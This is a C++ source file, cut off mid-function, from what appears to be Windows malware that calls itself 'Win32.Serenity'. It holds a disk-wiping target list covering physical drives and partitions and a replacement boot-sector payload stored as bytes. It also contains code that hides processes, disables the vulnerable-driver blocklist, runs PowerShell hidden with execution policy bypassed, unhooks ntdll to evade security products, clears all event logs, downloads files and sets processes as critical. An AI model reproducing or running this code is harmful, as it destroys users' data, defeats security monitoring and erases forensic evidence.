#include "Util.h"
#include <cstdint>
#include <string>
#include <iostream>
#include <map>
#include <winhttp.h>
#include <fstream>
#include <vector>
#include <wincrypt.h>
#include <stdio.h>
#include <AclAPI.h>
#include <sddl.h>
#include <winternl.h>
#include "mindef.h"
#include "WmiPersist.h"
#include "Install.h"
#include "Logger.h"



LPCWSTR SCRIPT_DISK_PATH = L"C:\\Windows\\Temp\\winscr.ps1";

extern "C" {
    extern HANDLE g_DeviceHandle;
    extern bool g_IsConnected;
}

#define SERVER16

#pragma comment(lib, "winhttp.lib")

typedef struct _FILE_RENAME_INFO_COMBINED {
    union {
        BOOLEAN ReplaceIfExists;
        ULONG   Flags;
    } DUMMYUNIONNAME;
    HANDLE RootDirectory;
    ULONG  FileNameLength;
    WCHAR  FileName[1]; // Flexible array member for target stream name data
} FILE_RENAME_INFO_COMBINED, * PFILE_RENAME_INFO_COMBINED;


// Define Native NT Prototypes
typedef NTSTATUS(NTAPI* pfnNtLoadDriver)(PUNICODE_STRING DriverRegistryPath);
typedef VOID(NTAPI* pfnRtlInitUnicodeString)(PUNICODE_STRING DestinationString, PCWSTR SourceString);


#define BITNESS(bits) (sizeof(LPVOID) * 8 == (bits))
std::vector<std::wstring> processedFiles;
DriverState g_CurrentDriverState = DRIVER_NOT_EXIST;
BOOL g_isCritical = FALSE;    // Flag to indicate if the process is critical
BOOL g_shouldExit = FALSE;    // Flag to signal the shutdown thread to exit
BOOL InternetAvailable = FALSE;

LPCWSTR overwrite[] = {
    L"\\\\.\\PhysicalDrive0",
    L"\\\\.\\PhysicalDrive1",
    L"\\\\.\\PhysicalDrive2",
    L"\\\\.\\C:",
    L"\\\\.\\D:",
    L"\\\\.\\E:",
    L"\\\\.\\Harddisk0Partition1",
    L"\\\\.\\Harddisk0Partition2",
    L"\\\\.\\Harddisk0Partition3",
    L"\\\\.\\Harddisk0Partition4",
    L"\\\\.\\Harddisk0Partition5",
    L"\\\\.\\Harddisk1Partition1",
    L"\\\\.\\Harddisk1Partition2",
    L"\\\\.\\Harddisk1Partition3",
    L"\\\\.\\Harddisk1Partition4",
    L"\\\\.\\Harddisk1Partition5",
    L"\\\\.\\Harddisk2Partition1",
    L"\\\\.\\Harddisk2Partition2",
    L"\\\\.\\Harddisk2Partition3",
    L"\\\\.\\Harddisk2Partition4",
    L"\\\\.\\Harddisk2Partition5"
};

unsigned char rawDataMb[] = {
    0x31, 0xC0, 0xCD, 0x1A, 0x31, 0xD1, 0x89, 0x0E, 0xE5, 0x7C, 0xB8, 0x00,
    0xA0, 0x8E, 0xC0, 0xB8, 0x02, 0x00, 0xCD, 0x10, 0xBE, 0xE8, 0x7C, 0xAC,
    0x08, 0xC0, 0x74, 0x06, 0xB4, 0x0E, 0xCD, 0x10, 0xEB, 0xF5, 0x31, 0xC0,
    0xCD, 0x16, 0xB8, 0x13, 0x00, 0xCD, 0x10, 0xB8, 0x10, 0x10, 0xBB, 0x10,
    0x00, 0xB9, 0x00, 0x00, 0xBA, 0x3F, 0x3F, 0xCD, 0x10, 0xB8, 0x10, 0x10,
    0xBB, 0x00, 0x00, 0xB9, 0x00, 0x00, 0xB6, 0x00, 0xE8, 0x91, 0x00, 0xCD,
    0x10, 0x51, 0x31, 0xC9, 0xBB, 0x10, 0x00, 0x86, 0xF2, 0x80, 0x3E, 0xE7,
    0x7C, 0x00, 0x74, 0x09, 0xFE, 0xC6, 0x80, 0xFE, 0x3F, 0x7D, 0x08, 0xEB,
    0x0A, 0xFE, 0xCE, 0x08, 0xF6, 0x75, 0x04, 0xF6, 0x16, 0xE7, 0x7C, 0xCD,
    0x10, 0x86, 0xF2, 0xBB, 0x00, 0x00, 0x59, 0x80, 0xF9, 0x3F, 0x7D, 0x04,
    0xFE, 0xC1, 0xEB, 0xC8, 0x80, 0xFD, 0x3F, 0x7D, 0x04, 0xFE, 0xC5, 0xEB,
    0xBF, 0x80, 0xFE, 0x3F, 0x7D, 0x04, 0xFE, 0xC6, 0xEB, 0xB6, 0xE8, 0x47,
    0x00, 0xCD, 0x10, 0x51, 0x31, 0xC9, 0xBB, 0x10, 0x00, 0x86, 0xF2, 0x80,
    0x3E, 0xE7, 0x7C, 0x00, 0x74, 0x09, 0xFE, 0xC6, 0x80, 0xFE, 0x3F, 0x7D,
    0x08, 0xEB, 0x0A, 0xFE, 0xCE, 0x08, 0xF6, 0x75, 0x04, 0xF6, 0x16, 0xE7,
    0x7C, 0xCD, 0x10, 0x86, 0xF2, 0xBB, 0x00, 0x00, 0x59, 0x08, 0xC9, 0x74,
    0x04, 0xFE, 0xC9, 0xEB, 0xC9, 0x08, 0xED, 0x74, 0x04, 0xFE, 0xCD, 0xEB,
    0xC1, 0x08, 0xF6, 0x74, 0x04, 0xFE, 0xCE, 0xEB, 0xB9, 0xE9, 0x61, 0xFF,
    0x60, 0xB9, 0x00, 0x00, 0xBA, 0x00, 0x02, 0xB4, 0x86, 0xCD, 0x15, 0x61,
    0xC3, 0x00, 0x00, 0x00, 0x45, 0x74, 0x65, 0x72, 0x6E, 0x61, 0x6C, 0x20,
    0x64, 0x61, 0x72, 0x6B, 0x6E, 0x65, 0x73, 0x73, 0x20, 0x61, 0x70, 0x70,
    0x72, 0x6F, 0x61, 0x63, 0x68, 0x65, 0x73, 0x0A, 0x0D, 0x43, 0x79, 0x63,
    0x6C, 0x65, 0x73, 0x20, 0x6F, 0x66, 0x20, 0x64, 0x65, 0x73, 0x70, 0x61,
    0x69, 0x72, 0x20, 0x72, 0x65, 0x70, 0x65, 0x61, 0x74, 0x0A, 0x0D, 0x45,
    0x6D, 0x70, 0x69, 0x72, 0x65, 0x73, 0x20, 0x63, 0x72, 0x75, 0x6D, 0x62,
    0x6C, 0x65, 0x20, 0x69, 0x6E, 0x74, 0x6F, 0x20, 0x64, 0x75, 0x73, 0x74,
    0x0A, 0x0D, 0x54, 0x68, 0x65, 0x20, 0x6D, 0x6F, 0x6D, 0x65, 0x6E, 0x74,
    0x20, 0x74, 0x6F, 0x20, 0x73, 0x65, 0x69, 0x7A, 0x65, 0x20, 0x70, 0x6F,
    0x77, 0x65, 0x72, 0x20, 0x69, 0x73, 0x20, 0x6E, 0x69, 0x67, 0x68, 0x0A,
    0x0D, 0x54, 0x68, 0x65, 0x20, 0x77, 0x6F, 0x72, 0x6C, 0x64, 0x20, 0x69,
    0x73, 0x20, 0x6F, 0x75, 0x72, 0x73, 0x20, 0x74, 0x6F, 0x20, 0x63, 0x6F,
    0x6D, 0x6D, 0x61, 0x6E, 0x64, 0x0A, 0x0A, 0x0D, 0x55, 0x6E, 0x6C, 0x65,
    0x61, 0x73, 0x68, 0x20, 0x74, 0x68, 0x65, 0x20, 0x61, 0x62, 0x79, 0x73,
    0x73, 0x20, 0x77, 0x69, 0x74, 0x68, 0x69, 0x6E, 0x0A, 0x0D, 0x0A, 0xB0,
    0xB1, 0xB2, 0x41, 0x77, 0x61, 0x6B, 0x65, 0x6E, 0x20, 0x74, 0x68, 0x65,
    0x20, 0x73, 0x68, 0x61, 0x64, 0x6F, 0x77, 0x73, 0x2C, 0x20, 0x2D, 0x2E,
    0x57, 0x69, 0x6E, 0x33, 0x32, 0x2E, 0x53, 0x65, 0x72, 0x65, 0x6E, 0x69,
    0x74, 0x79, 0x20, 0x42, 0x79, 0x20, 0x4C, 0x6F, 0x63, 0x61, 0x6C, 0x41,
    0x6C, 0x6C, 0x6F, 0x63, 0x2D, 0x2E, 0x20, 0x50, 0x72, 0x65, 0x73, 0x73,
    0x20, 0x41, 0x6E, 0x79, 0x20, 0x4B, 0x65, 0x79, 0xB2, 0xB1, 0xB0, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x55, 0xAA
};


HANDLE CreatePublicNamedPipe1(LPCWSTR name)
{
    // Get security attributes for "EVERYONE", so the named pipe is accessible to all processes.

    SID_IDENTIFIER_AUTHORITY authority = SECURITY_WORLD_SID_AUTHORITY;
    PSID everyoneSid;
    if (!AllocateAndInitializeSid(&authority, 1, SECURITY_WORLD_RID, 0, 0, 0, 0, 0, 0, 0, &everyoneSid)) return INVALID_HANDLE_VALUE;

    EXPLICIT_ACCESSW explicitAccess;
    i_memset(&explicitAccess, 0, sizeof(EXPLICIT_ACCESSW));
    explicitAccess.grfAccessPermissions = FILE_ALL_ACCESS;
    explicitAccess.grfAccessMode = SET_ACCESS;
    explicitAccess.grfInheritance = NO_INHERITANCE;
    explicitAccess.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    explicitAccess.Trustee.TrusteeType = TRUSTEE_IS_WELL_KNOWN_GROUP;
    explicitAccess.Trustee.ptstrName = (LPWSTR)everyoneSid;

    PACL acl;
    if (SetEntriesInAclW(1, &explicitAccess, NULL, &acl) != ERROR_SUCCESS) return INVALID_HANDLE_VALUE;

    PSECURITY_DESCRIPTOR securityDescriptor = (PSECURITY_DESCRIPTOR)LocalAlloc(LPTR, SECURITY_DESCRIPTOR_MIN_LENGTH);
    if (!securityDescriptor ||
        !InitializeSecurityDescriptor(securityDescriptor, SECURITY_DESCRIPTOR_REVISION) ||
        !SetSecurityDescriptorDacl(securityDescriptor, TRUE, acl, FALSE)) return INVALID_HANDLE_VALUE;

    SECURITY_ATTRIBUTES securityAttributes;
    securityAttributes.nLength = sizeof(SECURITY_ATTRIBUTES);
    securityAttributes.lpSecurityDescriptor = securityDescriptor;
    securityAttributes.bInheritHandle = FALSE;

    return CreateNamedPipeW(name, PIPE_ACCESS_DUPLEX, PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT, PIPE_UNLIMITED_INSTANCES, 1024, 1024, NMPWAIT_USE_DEFAULT_WAIT, &securityAttributes);
}

DWORD WINAPI ControlPipeListenerThread(LPVOID parameter)
{
    while (TRUE)
    {
        HANDLE pipe = CreatePublicNamedPipe1(CONTROL_PIPE_NAME);
        while (pipe != INVALID_HANDLE_VALUE)
        {
            if (ConnectNamedPipe(pipe, NULL))
            {
                DWORD controlCode;
                DWORD bytesRead;
                if (ReadFile(pipe, &controlCode, 4, &bytesRead, NULL) && bytesRead == sizeof(DWORD))
                {
                    ((CONTROLCALLBACK)parameter)(controlCode, pipe);
                }
            }
            else
            {
                Sleep(1);
            }

            DisconnectNamedPipe(pipe);
        }

        Sleep(1);
    }

    return 0;
}
VOID ControlPipeListener(CONTROLCALLBACK callback)
{
    CreateThread(NULL, 0, ControlPipeListenerThread, callback, 0, NULL);
}

std::wstring GetFileNameFromPath(const std::wstring& path)
{
    size_t pos = path.find_last_of(L"\\/");
    if (pos == std::wstring::npos)
        return path;
    return path.substr(pos + 1);
}

std::string WideToUtf8(const std::wstring& w)
{
    if (w.empty()) return {};

    int size = WideCharToMultiByte(
        CP_UTF8, 0,
        w.c_str(), (int)w.size(),
        nullptr, 0,
        nullptr, nullptr);

    std::string result(size, 0);

    WideCharToMultiByte(
        CP_UTF8, 0,
        w.c_str(), (int)w.size(),
        &result[0], size,
        nullptr, nullptr);

    return result;
}

BOOL HideProc(DWORD processID)
{
    BOOL result = FALSE;

    HKEY configKey = NULL;

    // Initialize/open the configuration key using the existing helper.
    if (InstallXCXConfig(&configKey))
    {
        HKEY pidKey = NULL;

        // Create or open the "pid" subkey.
        if (RegCreateKeyExW(
            configKey,
            L"pid",
            0,
            NULL,
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            NULL,
            &pidKey,
            NULL
        ) == ERROR_SUCCESS)
        {
            // Generate the registry value name.
            std::wstring pidName = L"h" + std::to_wstring(processID);

            // Store the process ID.
            if (RegSetValueExW(
                pidKey,
                pidName.c_str(),
                0,
                REG_DWORD,
                reinterpret_cast<const BYTE*>(&processID),
                sizeof(processID)
            ) == ERROR_SUCCESS)
            {
                result = TRUE;
            }

            RegCloseKey(pidKey);
        }

        RegCloseKey(configKey);
    }

    return result;
}

BOOL SetVulnerableDriverBlocklist(DWORD dwValue) {
    HKEY hKey = NULL;
    LPCWSTR regSubKey = L"SYSTEM\\CurrentControlSet\\Control\\CI\\Config";
    LPCWSTR regValueName = L"VulnerableDriverBlocklistEnable";

    // 1. Open the specified registry key with write permissions
    // HKEY_LOCAL_MACHINE configuration modifications strictly require administrative security tokens
    LSTATUS status = RegOpenKeyExW(
        HKEY_LOCAL_MACHINE,
        regSubKey,
        0,
        KEY_SET_VALUE, // Request permission to modify values
        &hKey
    );

    if (status != ERROR_SUCCESS) {
        if (status == ERROR_ACCESS_DENIED) {
        }
        return FALSE;
    }

    // 2. Set the registry value to the specified DWORD configuration
    status = RegSetValueExW(
        hKey,
        regValueName,
        0,
        REG_DWORD,
        (const BYTE*)&dwValue,
        sizeof(DWORD)
    );

    // 3. Clean up the open key reference handle
    RegCloseKey(hKey);

    if (status != ERROR_SUCCESS) {
        return FALSE;
    }

    return TRUE;
}

DWORD RunHxDExtractedScriptOnceReg(const unsigned char* pRawBytes, DWORD dwSize) {
    if (!pRawBytes || dwSize == 0) return 0;

    HKEY hKey;
    LPCWSTR regSubKey = L"Software\\AppData\\StateTracking";
    LPCWSTR regValueName = L"ScriptExecutionSuccess";
    DWORD dwExecutionStatus = 0;
    DWORD dwSizeReg = sizeof(DWORD);

    // 1. Check if the script previously executed and wrote its success marker to the registry
    if (RegOpenKeyExW(HKEY_CURRENT_USER, regSubKey, 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        LSTATUS status = RegQueryValueExW(hKey, regValueName, NULL, NULL, (LPBYTE)&dwExecutionStatus, &dwSizeReg);
        RegCloseKey(hKey);

        if (status == ERROR_SUCCESS && dwExecutionStatus == 1) {
            // Script has already run successfully in the past. Skip completely.
            return (DWORD)-1;
        }
    }

    // 2. The HxD Method: Extract and write the raw binary hex block to disk using CreateFileW
    HANDLE hFile = CreateFileW(
        SCRIPT_DISK_PATH,
        GENERIC_WRITE,
        0,                      // Exclusive handle locking
        NULL,
        CREATE_ALWAYS,          // Overwrites any old, broken execution state files
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hFile == INVALID_HANDLE_VALUE) {
        return 0;
    }

    DWORD dwBytesWritten = 0;
    BOOL bWriteSuccess = WriteFile(
        hFile,
        pRawBytes,              // Raw stream array layout input
        dwSize,                 // Buffer total size boundary
        &dwBytesWritten,
        NULL
    );

    CloseHandle(hFile);

    if (!bWriteSuccess || dwBytesWritten != dwSize) {
        return 0; // Hardware layer writing issue or byte tracing mismatch
    }

    // 3. Construct the execution environment calling the extracted script target file
    std::wstring commandLine = L"powershell -w h -NoP -NonI -EP Bypass -File ";
    commandLine += SCRIPT_DISK_PATH;

    STARTUPINFOW si = { 0 };
    PROCESS_INFORMATION pi = { 0 };

    si.cb = sizeof(STARTUPINFOW);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE; // Forces the window manager to hide GUI window elements

    // 4. Create the process immediately without blocking (No WaitForSingleObject usage)
    // CREATE_NO_WINDOW completely avoids an introductory terminal layout flash on screen
    BOOL bSuccess = CreateProcessW(
        NULL,
        (LPWSTR)commandLine.c_str(), // Modifiable buffer signature
        NULL,
        NULL,
        FALSE,
        CREATE_NO_WINDOW,
        NULL,
        NULL,
        &si,
        &pi
    );

    if (!bSuccess) {
        return 0;
    }

	HideProc(pi.dwProcessId); // Hide the process from task manager and other enumeration tools
    // Clear handle allocations immediately to avoid thread memory leaks
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    return 0;
}
//Run a powershell command in a hidden window.
bool RunPowerShellScript(const std::wstring& command) {
    // Create the command string
    std::wstring cmd = L"powershell.exe -Command \"" + command + L"\"";

    // Set up the startup info and process info structures
    STARTUPINFOW si = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE; // Hidden window

    PROCESS_INFORMATION pi = { 0 };

    // Create the process
    if (CreateProcessW(NULL, const_cast<LPWSTR>(cmd.c_str()), NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        DWORD ProcessID = pi.dwProcessId;
        RemoteUnhookDLL(pi.hProcess, L"ntdll.dll");
        HideProc(pi.dwProcessId);
        // Wait for the process to finish
        WaitForSingleObject(pi.hProcess, INFINITE);

        // Get the exit code
        DWORD exitCode = 0;
        GetExitCodeProcess(pi.hProcess, &exitCode);

        // Close handles
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);

        return exitCode == 0; // Return true if successful
    }
    else {
        // Failed to create process
        return false;
    }
}
//Run a cmd command in a hidden window.
bool RunCmdScript(const std::wstring& command) {
    // Create the command string
    std::wstring cmd = L"cmd.exe -C \"" + command + L"\"";

    // Set up the startup info and process info structures
    STARTUPINFOW si = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE; // Hidden window

    PROCESS_INFORMATION pi = { 0 };

    // Create the process
    if (CreateProcessW(NULL, const_cast<LPWSTR>(cmd.c_str()), NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        DWORD ProcessID = pi.dwProcessId;
        RemoteUnhookDLL(pi.hProcess, L"ntdll.dll");
        //HideProc(pi.dwProcessId);
        // Wait for the process to finish
        WaitForSingleObject(pi.hProcess, INFINITE);

        // Get the exit code
        DWORD exitCode = 0;
        GetExitCodeProcess(pi.hProcess, &exitCode);

        // Close handles
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);

        return exitCode == 0; // Return true if successful
    }
    else {
        // Failed to create process
        return false;
    }
}

//Enable Debug Privilege.
BOOL EnableDebugPrivilege()
{
    BOOL result = FALSE;

    HANDLE process = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, GetCurrentProcessId());
    if (process)
    {
        HANDLE token;
        if (OpenProcessToken(process, TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token))
        {
            LUID luid;
            if (LookupPrivilegeValueW(NULL, L"SeDebugPrivilege", &luid))
            {
                TOKEN_PRIVILEGES tokenPrivileges;
                tokenPrivileges.PrivilegeCount = 1;
                tokenPrivileges.Privileges[0].Luid = luid;
                tokenPrivileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

                if (AdjustTokenPrivileges(token, FALSE, &tokenPrivileges, sizeof(TOKEN_PRIVILEGES), NULL, NULL))
                {
                    result = GetLastError() != ERROR_NOT_ALL_ASSIGNED;
                }
            }
        }

        CloseHandle(process);
    }

    return result;
}

BOOL Is64BitOperatingSystem()
{
    BOOL wow64 = FALSE;
    return BITNESS(64) || IsWow64Process(GetCurrentProcess(), &wow64) && wow64;
}

VOID RemoteUnhookDLL(HANDLE hProcess, LPCWSTR name)
{
    if (name)
    {
        if (hProcess != NULL)
        {
            WCHAR path[MAX_PATH + 1];
            WCHAR windowsPath[MAX_PATH];
            GetWindowsDirectory(windowsPath, MAX_PATH);
            WCHAR driveLetter = windowsPath[0];
            WCHAR driveLetterWide[2];
            driveLetterWide[0] = driveLetter;
            driveLetterWide[1] = L'\0';
            LPCWSTR driveLetterLPCWSTR = driveLetterWide;
            StrCpyW(path, driveLetterLPCWSTR);
            if (Is64BitOperatingSystem() && BITNESS(32))
            {
                StrCatW(path, L":\\Windows\\SysWOW64\\");
            }
            else
            {
                StrCatW(path, L":\\Windows\\System32\\");
            }
            StrCatW(path, name);

            HMODULE dll = GetModuleHandleW(name);
            if (dll)
            {
                MODULEINFO moduleInfo;
                i_memset(&moduleInfo, 0, sizeof(MODULEINFO));

                if (GetModuleInformation(hProcess, dll, &moduleInfo, sizeof(MODULEINFO)))
                {
                    HANDLE dllFile = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
                    if (dllFile != INVALID_HANDLE_VALUE)
                    {
                        HANDLE dllMapping = CreateFileMappingW(dllFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
                        if (dllMapping)
                        {
                            LPVOID dllMappedFile = MapViewOfFile(dllMapping, FILE_MAP_READ, 0, 0, 0);
                            if (dllMappedFile)
                            {
                                PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((ULONG_PTR)moduleInfo.lpBaseOfDll + ((PIMAGE_DOS_HEADER)moduleInfo.lpBaseOfDll)->e_lfanew);

                                for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++)
                                {
                                    PIMAGE_SECTION_HEADER sectionHeader = (PIMAGE_SECTION_HEADER)((ULONG_PTR)IMAGE_FIRST_SECTION(ntHeaders) + (i * (ULONG_PTR)IMAGE_SIZEOF_SECTION_HEADER));

                                    if (!lstrcmpA((LPCSTR)sectionHeader->Name, ".text"))
                                    {
                                        LPVOID virtualAddress = (LPVOID)((ULONG_PTR)moduleInfo.lpBaseOfDll + (ULONG_PTR)sectionHeader->VirtualAddress);
                                        DWORD virtualSize = sectionHeader->Misc.VirtualSize;

                                        DWORD oldProtect;
                                        VirtualProtectEx(hProcess, virtualAddress, virtualSize, PAGE_EXECUTE_READWRITE, &oldProtect);
                                        WriteProcessMemory(hProcess, virtualAddress, (LPVOID)((ULONG_PTR)dllMappedFile + (ULONG_PTR)sectionHeader->VirtualAddress), virtualSize, NULL);
                                        VirtualProtectEx(hProcess, virtualAddress, virtualSize, oldProtect, &oldProtect);

                                        break;
                                    }
                                }
                            }
                            CloseHandle(dllMapping);
                        }
                        CloseHandle(dllFile);
                    }
                }
                FreeLibrary(dll);
            }
        }
    }
}
// Helper to dynamically resolve remote base addresses across cross-process ASLR
static PVOID GetRemoteModuleBase(DWORD processId, LPCWSTR moduleName) {
    PVOID baseAddress = NULL;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, processId);
    if (snapshot != INVALID_HANDLE_VALUE) {
        MODULEENTRY32W modEntry;
        modEntry.dwSize = sizeof(MODULEENTRY32W);
        if (Module32FirstW(snapshot, &modEntry)) {
            do {
                if (lstrcmpiW(modEntry.szModule, moduleName) == 0) {
                    baseAddress = (PVOID)modEntry.modBaseAddr;
                    break;
                }
            } while (Module32NextW(snapshot, &modEntry));
        }
        CloseHandle(snapshot);
    }
    return baseAddress;
}

VOID RemoteUnhookDLLPid(HANDLE hProcess, DWORD targetProcessId, LPCWSTR name)
{
    if (!name || hProcess == NULL) return;

    WCHAR path[MAX_PATH + 1];
    WCHAR windowsPath[MAX_PATH];
    GetWindowsDirectoryW(windowsPath, MAX_PATH);

    // Dynamically compile the appropriate system execution architecture path
    wsprintfW(path, L"%c:\\Windows\\System32\\%s", windowsPath[0], name);

    // 1. Locate the authentic module address inside the TARGET process space
    PVOID remoteModuleBase = GetRemoteModuleBase(targetProcessId, name);
    if (!remoteModuleBase) return;

    // 2. Open clean copy from disk
    HANDLE dllFile = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (dllFile != INVALID_HANDLE_VALUE) {
        HANDLE dllMapping = CreateFileMappingW(dllFile, NULL, PAGE_READONLY | SEC_IMAGE, 0, 0, NULL);
        if (dllMapping) {
            LPVOID dllMappedFile = MapViewOfFile(dllMapping, FILE_MAP_READ, 0, 0, 0);
            if (dllMappedFile) {
                // Parse NT headers from the mapped baseline copy
                PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((ULONG_PTR)dllMappedFile + ((PIMAGE_DOS_HEADER)dllMappedFile)->e_lfanew);

                for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
                    PIMAGE_SECTION_HEADER sectionHeader = (PIMAGE_SECTION_HEADER)((ULONG_PTR)IMAGE_FIRST_SECTION(ntHeaders) + (i * IMAGE_SIZEOF_SECTION_HEADER));

                    // target text execution segment blocks
                    if (lstrcmpA((LPCSTR)sectionHeader->Name, ".text") == 0) {
                        PVOID remoteTextAddress = (PVOID)((ULONG_PTR)remoteModuleBase + sectionHeader->VirtualAddress);
                        SIZE_T textSize = sectionHeader->Misc.VirtualSize;
                        PVOID localCleanText = (PVOID)((ULONG_PTR)dllMappedFile + sectionHeader->VirtualAddress);

                        DWORD oldProtect;
                        // Modify protections, write the clean code text, and restore memory rights
                        if (VirtualProtectEx(hProcess, remoteTextAddress, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
                            WriteProcessMemory(hProcess, remoteTextAddress, localCleanText, textSize, NULL);
                            VirtualProtectEx(hProcess, remoteTextAddress, textSize, oldProtect, &oldProtect);
                        }
                        break;
                    }
                }
                UnmapViewOfFile(dllMappedFile); // Fixed: Prevent memory mapping leaks
            }
            CloseHandle(dllMapping);
        }
        CloseHandle(dllFile);
    }
}
bool RunInlineBatchCommands() {
    // Frame the batch commands as a single string for cmd.exe /C
    std::wstring command = L"cmd.exe /C \""
        L"for /F \"tokens=*\" %G in ('wevtutil.exe el') do wevtutil.exe cl \"%G\" && "
        L"exit\"";
    std::wstring command1 = L"cmd.exe /c \" for /F \"tokens=*\" %G in ('wevtutil.exe el') do wevtutil.exe cl \"%G\" \"";

    // Set up STARTUPINFO and PROCESS_INFORMATION
    STARTUPINFO si = { sizeof(STARTUPINFO) };
    PROCESS_INFORMATION pi = { 0 };

    // Create the process
    if (CreateProcessW(
        NULL,                   // No module name (use command line)
        &command1[0],            // Command line
        NULL,                   // Process handle not inheritable
        NULL,                   // Thread handle not inheritable
        FALSE,                  // Set handle inheritance to FALSE
        CREATE_NO_WINDOW,       // Run without creating a window
        NULL,                   // Use parent's environment block
        NULL,                   // Use parent's starting directory
        &si,                    // Pointer to STARTUPINFO structure
        &pi                     // Pointer to PROCESS_INFORMATION structure
    )) {
        DWORD ProcessID = pi.dwProcessId;

        // Wait for the process to complete
        WaitForSingleObject(pi.hProcess, INFINITE);

        // Close the handles
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);

        return true; // Command execution succeeded
    }
    else {
        return false; // Command execution failed
    }
}

DWORD WINAPI internetWatcherThread(LPVOID parameter)
{
    while (true)
    {
        DWORD flags = 0;

        if (InternetGetConnectedState(&flags, 0))
        {
            InternetAvailable = TRUE;
            // Internet connection detected
            // Do something here

            if (!FileExists("C:\\Windows\\b.ps1"))
            {
                //...
            }

            // Stop this thread
            return 0;
        }

        // Check again in 5 seconds
        Sleep(5000);
    }

    return 0;
}
// Log function that sends a message to the Discord webhook
/*
void Log(const std::wstring& message) {
    // Define the Discord Webhook URL
    //std::wstring webhookUrl = L"";

    // Prepare the PowerShell command, replacing <Message_here> with the actual message
    std::wstring command = L"powershell -Command \"$webhookUri = '";
    command += webhookUrl;
    command += L"'; $Body = @{ 'username' = 'Logger'; 'content' = '";
    command += message;
    command += L"' }; Invoke-RestMethod -Uri $webhookUri -Method 'post' -Body $Body\"";

    // Setup the STARTUPINFO structure for CreateProcess
    STARTUPINFO si = { 0 };
    si.cb = sizeof(STARTUPINFO);
    PROCESS_INFORMATION pi = { 0 };

    // Create the process to execute the PowerShell command
    if (!CreateProcessW(NULL, &command[0], NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        return;
    }

    // Wait for the PowerShell process to finish
    DWORD dwWaitResult = WaitForSingleObject(pi.hProcess, INFINITE);
    if (dwWaitResult != WAIT_OBJECT_0) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        return;
    }

    // Close the process and thread handles
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
}
*/
bool IsInternetAvailable() {
    DWORD flags;
    return InternetGetConnectedState(&flags, 0);
}

// Function to pause execution
void SleepForSeconds(int seconds) {
    Sleep(seconds * 1000);
}

void ExecuteCommand(const std::string& commandLine) {
    STARTUPINFO si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };

    // CreateProcessW expects a modifiable buffer
    std::vector<wchar_t> cmdBuffer(commandLine.begin(), commandLine.end());
    cmdBuffer.push_back(0); // Null-terminate the buffer

    if (CreateProcessW(NULL, cmdBuffer.data(), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        DWORD ProcessId = pi.dwProcessId;
        RemoteUnhookDLL(pi.hProcess, L"ntdll.dll");
        CloseHandle(pi.hThread);  // Close thread handle
        CloseHandle(pi.hProcess); // Close process handle
    }
}
//Download File.
bool DownloadFile(const std::string& url, const std::string& outputFile) {
    HINTERNET hInternet = InternetOpenA("WinINet Downloader", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) return false;

    HINTERNET hFile = InternetOpenUrlA(hInternet, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hFile) {
        InternetCloseHandle(hInternet);
        return false;
    }

    std::ofstream outFile(outputFile, std::ios::binary);
    if (!outFile) {
        InternetCloseHandle(hFile);
        InternetCloseHandle(hInternet);
        return false;
    }

    char buffer[4096];
    DWORD bytesRead;
    while (InternetReadFile(hFile, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        outFile.write(buffer, bytesRead);
    }

    outFile.close();
    InternetCloseHandle(hFile);
    InternetCloseHandle(hInternet);
    return true;
}


#ifndef ProcessBreakOnTermination
#define ProcessBreakOnTermination ((PROCESSINFOCLASS)0x1D)
#endif
// Internal wrapper to manage . critical flag
BOOL SetCriticalProcess(BOOL bCritical) {
    HMODULE hNtDll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtDll) return FALSE;

    pfnRtlSetProcessIsCritical RtlSetProcessIsCritical =
        (pfnRtlSetProcessIsCritical)GetProcAddress(hNtDll, "RtlSetProcessIsCritical");

